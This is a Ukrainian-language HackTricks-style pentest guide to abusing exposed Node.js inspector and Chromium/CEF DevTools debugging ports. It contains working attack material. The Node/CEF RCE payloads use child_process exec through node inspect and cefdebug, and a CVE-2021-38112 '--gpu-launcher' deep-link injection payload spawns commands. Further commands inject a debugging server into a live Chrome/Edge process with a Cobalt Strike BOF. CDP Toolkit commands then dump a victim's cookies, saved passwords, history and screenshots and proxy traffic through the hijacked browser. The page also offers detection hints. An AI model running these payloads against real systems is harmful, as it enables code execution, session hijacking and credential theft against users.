# <span class="translation-source-anchor" id="node-inspectorcef-debug-abuse"></span>Зловживання інспектором Node/налагодженням CEF

{{#include ../../banners/hacktricks-training.md}}

Серед практичних прикладів із минулого — покроковий посібник Multimaster і атака на налагоджувач Visual Studio Code CVE-2019-1414; використовуйте їх як контекст для конкретних версій, а не припускайте, що кожна актуальна ціль на Electron або Chromium має ті самі можливості.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="basic-information"></span>Основна інформація

[З документації](https://nodejs.org/learn/getting-started/debugging): під час запуску з перемикачем `--inspect` процес Node.js очікує на підключення клієнта налагодження. За **замовчуванням** він очікує на підключення за адресою хоста й портом **`127.0.0.1:9229`**. Кожному процесу також призначається **унікальний** **UUID**.<sup>[[4]](#references)</sup>

Щоб підключитися, клієнти інспектора мають знати й указати адресу хоста, порт і UUID. Повна URL-адреса матиме приблизно такий вигляд: `ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e`.<sup>[[4]](#references)</sup>

> [!WARNING]
> Оскільки **налагоджувач має повний доступ до середовища виконання Node.js**, зловмисник, який може підключитися до цього порту, може виконувати довільний код від імені процесу Node.js (**потенційне підвищення привілеїв**).<sup>[[4]](#references)</sup>

Інспектор можна запустити кількома способами:<sup>[[4]](#references)</sup>

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk also pauses at the start of the user script

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

Після запуску процесу з інспектором з’явиться щось на кшталт такого:<sup>[[4]](#references)</sup>

```
Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
```

Процеси на основі **CEF** (**Chromium Embedded Framework**) можуть відкривати налагоджувач за допомогою `--remote-debugging-port=9222`. У цьому разі доступ до браузера надається через [**протокол Chrome DevTools**](https://chromedevtools.github.io/devtools-protocol/), а не через інспектор Node.js, тому корисне навантаження, що використовує `process` Node.js, за замовчуванням непридатне.<sup>[[2]](#references)[[5]](#references)</sup>

Після запуску браузера з налагодженням з’явиться щось на кшталт такого:<sup>[[2]](#references)[[5]](#references)</sup>

```
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369
```

### <span class="translation-source-anchor" id="enumerating-and-driving-a-cdp-endpoint"></span>Виявлення кінцевої точки CDP і керування нею

Кінцеві точки виявлення HTTP розрізняють WebSocket **браузера** та WebSocket окремих **цілей** (вкладок, воркерів, розширень тощо). Для отримання кінцевої точки браузера виконайте запит до `/json/version`, а для отримання цілей — до `/json/list`; потім можна напряму керувати значеннями `webSocketDebuggerUrl`, що повертаються, за допомогою повідомлень, подібних до JSON-RPC, у CDP.<sup>[[5]](#references)</sup>

```bash
# Browser metadata and browser-level WebSocket
curl -s http://127.0.0.1:9222/json/version | jq

# Pages/workers and their target-level WebSockets
curl -s http://127.0.0.1:9222/json/list |
  jq '.[] | {id, type, title, url, webSocketDebuggerUrl}'

BROWSER_WS=$(curl -s http://127.0.0.1:9222/json/version | jq -r .webSocketDebuggerUrl)
PAGE_WS=$(curl -s http://127.0.0.1:9222/json/list | jq -r '[.[] | select(.type=="page")][0].webSocketDebuggerUrl')
```

Наприклад, підключіться за допомогою `websocat "$BROWSER_WS"` і надішліть `{"id":1,"method":"Target.getTargets"}` або `{"id":2,"method":"Storage.getCookies"}`. Для цілі-сторінки (`websocat "$PAGE_WS"`) метод `Runtime.evaluate` виконується в її рендерері, а `Page.captureScreenshot` повертає знімок екрана в кодуванні base64. `document.cookie` не може показати файли cookie з прапорцем `HttpOnly`, тоді як `Storage.getCookies` запитує сховище файлів cookie браузера.<sup>[[5]](#references)</sup>

```json
{"id":3,"method":"Runtime.evaluate","params":{"expression":"({url:location.href,title:document.title,cookie:document.cookie})","returnByValue":true}}
{"id":4,"method":"Page.captureScreenshot","params":{"format":"png"}}
```

### Браузери, WebSocket і політика одного джерела <a href="#browsers-websockets-and-same-origin-policy" id="browsers-websockets-and-same-origin-policy"></a>

Відкриті в браузері вебсайти можуть надсилати запити WebSocket і HTTP відповідно до моделі безпеки браузера. Необхідне **початкове HTTP-з’єднання** , щоб **отримати унікальний ідентифікатор сеансу налагодження**. **Політика одного джерела** **не дозволяє** вебсайтам установлювати **це HTTP-з’єднання**. Для додаткового захисту від [**атак із повторним прив’язуванням DNS**](https://en.wikipedia.org/wiki/DNS_rebinding)**,** Node.js перевіряє, що в заголовках **'Host'** для з’єднання вказано або **IP-адресу** , або **`localhost`** саме в такому вигляді.<sup>[[4]](#references)</sup>

> [!TIP]
> Цей **захід безпеки запобігає використанню інспектора для запуску коду** шляхом **простого надсилання HTTP-запиту** (що можна було б зробити, скориставшись вразливістю SSRF).<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="starting-inspector-in-running-processes"></span>Запуск інспектора в запущених процесах

Можна надіслати **сигнал SIGUSR1** запущеному процесу Node.js, щоб змусити його **запустити інспектор** на порту за замовчуванням. Однак зауважте, що для цього потрібні достатні привілеї, тож це може надати вам **привілейований доступ до інформації всередині процесу** , але не пряме підвищення привілеїв.<sup>[[4]](#references)</sup>

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

> [!TIP]
> Це корисно в контейнерах, оскільки **зупинити процес і запустити новий** із параметром `--inspect` — **не варіант** , адже **контейнер** буде **завершено** разом із процесом.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="connect-to-inspectordebugger"></span>Підключення до інспектора/налагоджувача

Щоб підключитися до **браузера на базі Chromium**, можна перейти за URL-адресою `chrome://inspect` або `edge://inspect` у Chrome чи Edge відповідно. Натиснувши кнопку «Налаштувати», слід переконатися, що **цільовий хост і порт** указано правильно. На зображенні показано приклад віддаленого виконання коду (RCE):<sup>[[2]](#references)[[4]](#references)</sup>

![Після цього з’явиться URL-адреса для доступу до налагоджувача, наприклад ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d — підключення до інспектора/налагоджувача: щоб підключитися до браузера на базі Chromium,...](<../../images/image (674).png>)

За допомогою **командного рядка** можна підключитися до налагоджувача/інспектора так:<sup>[[2]](#references)[[4]](#references)</sup>

```bash
node inspect <ip>:<port>
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

Інструмент [**https://github.com/taviso/cefdebug**](https://github.com/taviso/cefdebug) дає змогу **знаходити інспектори**, запущені локально, і **впроваджувати в них код**.<sup>[[2]](#references)</sup>

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

> [!TIP]
> Зауважте, що **експлойти RCE для Node.js не спрацюють** , якщо підключитися до браузера через [**протокол Chrome DevTools**](https://chromedevtools.github.io/devtools-protocol/) (потрібно переглянути API, щоб знайти цікаві можливості для використання цього протоколу).<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="rce-in-nodejs-debuggerinspector"></span>RCE в налагоджувачі/інспекторі Node.js

> [!TIP]
> Якщо ви шукали спосіб отримати [**RCE через XSS в Electron, перегляньте цю сторінку.**](../../desktop-application-security/electron-desktop-apps/index.html)

Серед поширених способів отримати **RCE** , коли можна **підключитися** до **інспектора** Node.js, — використовувати щось на кшталт наведеного нижче (схоже, це **не спрацює під час підключення через протокол Chrome DevTools**):<sup>[[2]](#references)</sup>

```javascript
process.mainModule.require("child_process").exec("calc")
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require("child_process").spawnSync("calc.exe")
Browser.open(JSON.stringify({ url: "c:\\windows\\system32\\calc.exe" }))
```

## <span class="translation-source-anchor" id="chrome-devtools-protocol-payloads"></span>Корисні дані для протоколу Chrome DevTools

Опис API можна переглянути тут: [https://chromedevtools.github.io/devtools-protocol/](https://chromedevtools.github.io/devtools-protocol/).<sup>[[5]](#references)</sup>
У цьому розділі я просто перелічу цікаві речі, які, на мою думку, використовували для експлуатації цього протоколу.

### <span class="translation-source-anchor" id="chrome-136-default-profile-restriction"></span>Обмеження профілю за замовчуванням у Chrome 136+

Починаючи з **Chrome 136**, Chrome ігнорує параметри `--remote-debugging-port` і `--remote-debugging-pipe`, якщо вони вказують на **каталог даних Chrome за замовчуванням**. Цей параметр потрібно використовувати разом із нестандартним `--user-data-dir`. Окремий ключ шифрування та ізольований стан браузера в такому каталозі не дають простому способу з прапорцями розкрити звичайний автентифікований профіль користувача. Не слід вважати, що це обмеження, специфічне для Chrome, поширюється на старіші збірки Chrome, Chrome for Testing, програми на Electron/CEF або інші похідні від Chromium без попередньої перевірки.<sup>[[14]](#references)</sup>

```bash
# Valid current-Chrome debugging setup, but this is a new isolated profile
google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/chrome-cdp-lab
```

Отже, виявлення запущеного процесу Chrome, у командному рядку якого є лише `--remote-debugging-port`, **не** доводить, що CDP активовано. Перевірте наявність слухача й `/json/version`, а також з’ясуйте, який саме профіль його використовує.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="parameter-injection-via-deep-links"></span>Ін’єкція параметрів через глибокі посилання

У дослідженні безпеки [**CVE-2021-38112**](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/) компанія Rhino виявила, що застосунок на базі CEF **зареєстрував у системі власний UR**I (workspaces://index.html) який отримував повний URI, а потім **запускав застосу**нок на базі CEF із конфігурацією, яку частково формували на основі цього URI.<sup>[[8]](#references)</sup>

Було виявлено, що параметри URI декодувалися з URL-кодування та використовувалися для запуску базового застосунку CEF, що давало змогу користувачеві **впровадити** прапорець **`--gpu-launcher`** у **командний рядок** і виконувати довільні команди.<sup>[[8]](#references)</sup>

Отже, корисне навантаження на кшталт:

```
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE
```

Запустить calc.exe.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-files"></span>Перезапис файлів

Змініть папку, у яку **зберігатимуться завантажені файли** , і завантажте файл, щоб **перезаписати** часто використовуваний **вихідний код** застосунку своїм **шкідливим кодом**.<sup>[[5]](#references)[[6]](#references)</sup>

```javascript
ws = new WebSocket(url) //URL of the chrome devtools service
ws.send(
  JSON.stringify({
    id: 42069,
    method: "Browser.setDownloadBehavior",
    params: {
      behavior: "allow",
      downloadPath: "/code/",
    },
  })
)
```

### <span class="translation-source-anchor" id="webdriver-rce-and-exfiltration"></span>RCE та викрадення даних через WebDriver

STAR Labs продемонструвала, що доступні ззовні служби WebDriver/CDP можуть дозволити читання довільних файлів і віддалене виконання коду (RCE); у деяких конфігураціях ланцюжок експлуатації можна завершити за допомогою DNS-rebinding.<sup>[[9]](#references)</sup>

Служба WebDriver у ChromeDriver відрізняється від Chrome DevTools/CDP. Можливість [`goog:chromeOptions.binary`](https://developer.chrome.com/docs/chromedriver/capabilities) визначає виконуваний файл браузера, який запускається для нового сеансу. Якщо непривілейований користувач може отримати доступ до служби ChromeDriver, запущеної від імені root, і створити сеанс, указавши власний шлях до виконуваного файлу, такий запуск може перетнути межу привілеїв служби. Порожня відповідь `/sessions` не дає змоги визначити, чи можна створити нові сеанси. Перш ніж робити висновок про можливість використання цього шляху, перевірте власника процесу, фактичну доступність слухача, авторизацію сеансів, доступ до виконуваного файлу та обмеження середовища; самої назви процесу або стандартного порту недостатньо. [У рекомендаціях Google з безпеки](https://developer.chrome.com/docs/chromedriver/security-considerations) зазначено, що ChromeDriver слід запускати від імені непривілейованого облікового запису. Пасивне перерахування не повинно створювати сеанс WebDriver.

Історичні приклади з автоматизацією браузерів і безпекою Chromium наведено в матеріалі Counter про WebDriver та в проблемах Project Zero № 773, 1742 і 1944.<sup>[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)</sup>

### <span class="translation-source-anchor" id="enabling-cdp-inside-a-live-chromium-process"></span>Увімкнення CDP у запущеному процесі Chromium

Обмеження Chrome щодо профілю за замовчуванням блокує лише активацію через командний рядок. Якщо є достатній доступ від імені того самого користувача, щоб керувати процесом браузера, оригінальний [**CDP-Enabler**](https://github.com/deathflamingo/CDP-Enabler) і [**CDP-Enable-BOF**](https://github.com/kingofthenops/CDP-Enable-BOF) для Cobalt Strike викликають невивнесений Chromium метод `content::DevToolsAgentHost::StartRemoteDebuggingServer` усередині вже запущеного `chrome.exe` або `msedge.exe`. Отже, кінцева точка належить до справжнього профілю та зберігає його вкладки, розширення, файли cookie й автентифікований стан.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

Для звичайних процесів Chrome/Edge x64 BOF знаходить вікно браузера та завантажену `chrome.dll`/`msedge.dll`, сканує віддалений PE на наявність сигнатур із масками, виділяє заглушки й блок контексту, тимчасово замінює процедуру вікна, і виконує фінальний виклик у **потоці інтерфейсу користувача** браузера. Відповідні вхідні дані середовища виконання: `StartRemoteDebuggingServer`, `operator new` у Chromium, `TCPServerSocketFactory::CreateForHttpServer` і таблиця віртуальних методів фабрики. Виконання припиняється, якщо для будь-якої обов’язкової сигнатури не знайдено рівно один збіг.<sup>[[15]](#references)[[16]](#references)</sup>

BOF приймає режим браузера та необов’язковий порт. Після цього допоміжний скрипт може перевірити кінцеву точку й зібрати файли cookie; `chrome-iso` — це окремий шлях для межі ізоляції процесів Windows у Chrome.<sup>[[16]](#references)</sup>

```text
cdp-enable chrome
cdp-enable edge 9301
cdp-enable chrome-iso
python .\grab_cookies.py --port 9222 --output cookies.json
```

У шляху `chrome-iso` використовуються лише дескриптори із правами, обмеженими запитами до ізольованого процесу. Він визначає встановлену `chrome.dll`, розмір PE-образу якої відповідає образу в запущеному процесі, і розв’язує символи з цього локального образу, а потім використовує диспетчеризацію Chromium `WindowImpl`, синхронне повідомлення `WM_COPYDATA` і перехоплювач User32 на основі наявного образу, щоб дістатися до потоку інтерфейсу користувача.<sup>[[16]](#references)</sup>

> [!WARNING]
> Це техніка **маніпуляції процесом браузера після компрометації** , а не обхід мережевої автентифікації. Вона залежить від збірки, оскільки відповідні символи C++ не експортуються й можуть змінитися після оновлення браузера.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="refreshing-signatures-after-browser-updates"></span>Оновлення сигнатур після оновлень браузера

Використовуйте точну версію `chrome.dll` або `msedge.dll`, установлену на цільовій системі, і відповідний їй PDB. `symchk.exe` з Windows SDK завантажує символи; потім скрипти репозиторію знаходять `StartRemoteDebuggingServer`, визначають вхідні дані алокатора/фабрики сокетів або перевіряють кожну сигнатуру, вбудовану в BOF.<sup>[[16]](#references)[[18]](#references)</sup>

```powershell
# Run from a directory containing the exact target DLL
& 'C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\symchk.exe' /v chrome.dll /s 'srv*C:\symbols*https://chromium-browser-symsrv.commondatastorage.googleapis.com'
symchk /v /ocx edge-symchk.txt /s 'SRV*C:\symbols*https://msdl.microsoft.com/download/symbols' .\msedge.dll

python .\find_start_server.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll --validate-bof-signatures
```

Результат із нулем або кількома збігами не можна замінювати довільною адресою. Якщо відомий шаблон `operator new` або `CreateForHttpServer` змінився настільки, що на його основі неможливо створити нову маску, скористайтеся `pe_signature_finder.py` разом із PDB, щоб дослідити цей символ і визначити послідовність байтів, унікальну для цільового модуля.<sup>[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="authenticated-browser-extraction-with-cdp-toolkit"></span>Отримання даних автентифікованого браузера за допомогою CDP Toolkit

Ця техніка не розшифровує App-Bound Encryption (ABE) офлайн і не усуває прив’язку до пристрою. Натомість вона використовує легітимний браузер як **оракул розшифрування та проксі для автентифікованої взаємодії**: `Storage.getCookies` запитує файли cookie у сховищі запущеного браузера, тоді як сценарії навігації та запису екрана залишають запити, сховище, корпоративну автентифікацію та поведінку, прив’язану до пристрою, усередині наявного браузера жертви.<sup>[[17]](#references)[[18]](#references)</sup>

Після перенаправлення локального слухача CDP через проміжний вузол оператора [**CDP Toolkit**](https://github.com/kingofthenops/CDP-toolkit) може перелічити й зібрати типові артефакти.<sup>[[17]](#references)[[18]](#references)</sup>

```powershell
pip install -e .
cdptk discover --cdp-endpoint http://127.0.0.1:9222
cdptk tabs list --cdp-endpoint http://127.0.0.1:9222
cdptk cookies dump --cdp-endpoint http://127.0.0.1:9222 --out cookies.json
cdptk tabs screenshot 1 --cdp-endpoint http://127.0.0.1:9222 --out tab.png
cdptk history search azure --cdp-endpoint http://127.0.0.1:9222 --limit 50
cdptk bookmarks list --cdp-endpoint http://127.0.0.1:9222 --out bookmarks.json
cdptk saved-passwords list --cdp-endpoint http://127.0.0.1:9222
cdptk extensions list --cdp-endpoint http://127.0.0.1:9222
```

`discover`, `tabs list`, `cookies dump` і `tabs screenshot` — це здебільшого обгортки для `/json/version`, списку цілей, `Storage.getCookies` і `Page.captureScreenshot`. Для отримання історії, закладок, розширень і метаданих паролів потрібна тимчасова ціль WebUI `chrome://`/`edge://`: інструментарій чекає, доки відобразиться інтерфейс, перевіряє його модель або DOM, збирає результат і закриває ціль.<sup>[[17]](#references)[[18]](#references)</sup>

Команда `saved-passwords dump` іде далі: вона відкриває справжню сторінку збереженого облікового запису, фокусує поле облікових даних, вибирає вбудовану підказку автозаповнення за допомогою подій введення CDP і зчитує заповнені значення. Джерело/порт/шлях мають точно відповідати області збереженого пароля; видимий режим — надійний варіант за замовчуванням, оскільки спливаюче вікно з підказками є власним інтерфейсом браузера.<sup>[[17]](#references)[[18]](#references)</sup>

Для взаємодії в реальному часі `browser-takeover screencast` передає кадри та надсилає введені дані реальній цілі (зокрема у фоновому режимі або поза екраном). `browser-takeover proxy` натомість локально приймає HTTP- і HTTPS-запити `CONNECT` та надсилає запити до зовнішніх ресурсів через приховані цілі Chrome, а якщо приховані цілі недоступні — переходить до фонових вкладок; це зберігає мережевий контекст і контекст автентифікації жертви, але менш точно відтворює роботу складних клієнтських застосунків, оскільки вміст відповіді відображає браузер оператора.<sup>[[17]](#references)[[18]](#references)</sup>

Для виявлення не покладайтеся лише на телеметрію командного рядка `--remote-debugging-*`: також зіставляйте незвичні дескриптори й операції з пам’яттю у процесах браузера (`PROCESS_VM_OPERATION`, `PROCESS_VM_WRITE`, створення потоків), впровадження DLL і несподівані сокети прослуховування loopback, власником яких є Chrome/Edge.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Після експлуатації

У реальному середовищі, **після компрометації** ПК користувача, який використовує браузер на основі Chromium, історично застосовували техніку перезапуску браузера з увімкненим налагодженням і перенаправленням порту loopback. Це може розкрити стан перегляду вебсторінок жертви у продуктах/збірках, які досі приймають вибраний профіль, але Chrome 136+ не застосовуватиме цей спосіб до стандартного каталогу даних.<sup>[[7]](#references)[[14]](#references)</sup>

Нижче наведено початкову команду перезапуску для старіших або версійно-залежних цілей. Друга команда — підтримуваний спосіб для актуального Chrome, але вона створює ізольований профіль замість повторного відкриття звичайного автентифікованого сеансу жертви.<sup>[[7]](#references)[[14]](#references)</sup>

```powershell
# Historical: verify whether the target actually honors it
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"

# Current Chrome: CDP works, but against a new profile
Start-Process "Chrome" "--remote-debugging-port=9222 --user-data-dir=$env:TEMP\chrome-cdp"
```

Про специфічні для macOS методи перезапуску Chromium, роботи з розширеннями та CDP див. [Впровадження коду в Chromium у macOS](../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md).



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [HackTheBox — Multimaster (IppSec)](https://www.youtube.com/watch?v=iwR746pfTEc&t=6345s)
- [2] [taviso/cefdebug — інструмент для перевірки й експлуатації налагоджувача CEF/Chromium](https://github.com/taviso/cefdebug)
- [3] [CVE-2019-1414: віддалене виконання коду у Visual Studio Code через налагоджувач Chrome DevTools](https://iwantmore.pizza/posts/cve-2019-1414.html)
- [4] [Посібник із налагодження Node.js — початок роботи](https://nodejs.org/learn/getting-started/debugging)
- [5] [Протокол Chrome DevTools](https://chromedevtools.github.io/devtools-protocol/)
- [6] [Розбір corCTF 2021 — saasme (Larry Yuan)](https://larry.science/post/corctf-2021/#saasme-2-solves)
- [7] [Постексплуатація: зловживання функцією налагодження Chrome для віддаленого спостереження за сеансами перегляду вебсторінок і керування ними](https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/)
- [8] [CVE-2021-38112: віддалене виконання коду в AWS WorkSpaces](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)
- [9] [Ти зі мною говориш? Віддалене виконання коду через WebDriver за допомогою DNS rebinding і CDP (STAR Labs)](https://starlabs.sg/blog/2021/04-you-talking-to-me/)
- [10] [Протидія WebDriver — від бота до віддаленого виконання коду](https://medium.com/@knownsec404team/counter-webdriver-from-bot-to-rce-b5bfb309d148)
- [11] [Задача 773 Google Project Zero (трекер помилок Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=773)
- [12] [Задача 1742 Google Project Zero (трекер помилок Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1742)
- [13] [Задача 1944 Google Project Zero (трекер помилок Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1944)
- [14] [Зміни перемикачів віддаленого налагодження для підвищення безпеки — Chrome для розробників](https://developer.chrome.com/blog/remote-debugging-port)
- [15] [Впровадження CDP у запущений браузер Edge: детальний огляд інструментування браузера під час виконання](https://deathflamingo.com/blog/cdp_enabler/)
- [16] [kingofthenops/CDP-Enable-BOF](https://github.com/kingofthenops/CDP-Enable-BOF)
- [17] [kingofthenops/CDP-toolkit](https://github.com/kingofthenops/CDP-toolkit)
- [18] [SpecterOps — Повернення Cookie Monster](https://specterops.io/blog/2026/08/13/chrome-devtools-protocol-cookie-theft/)
{{#include ../../banners/hacktricks-training.md}}
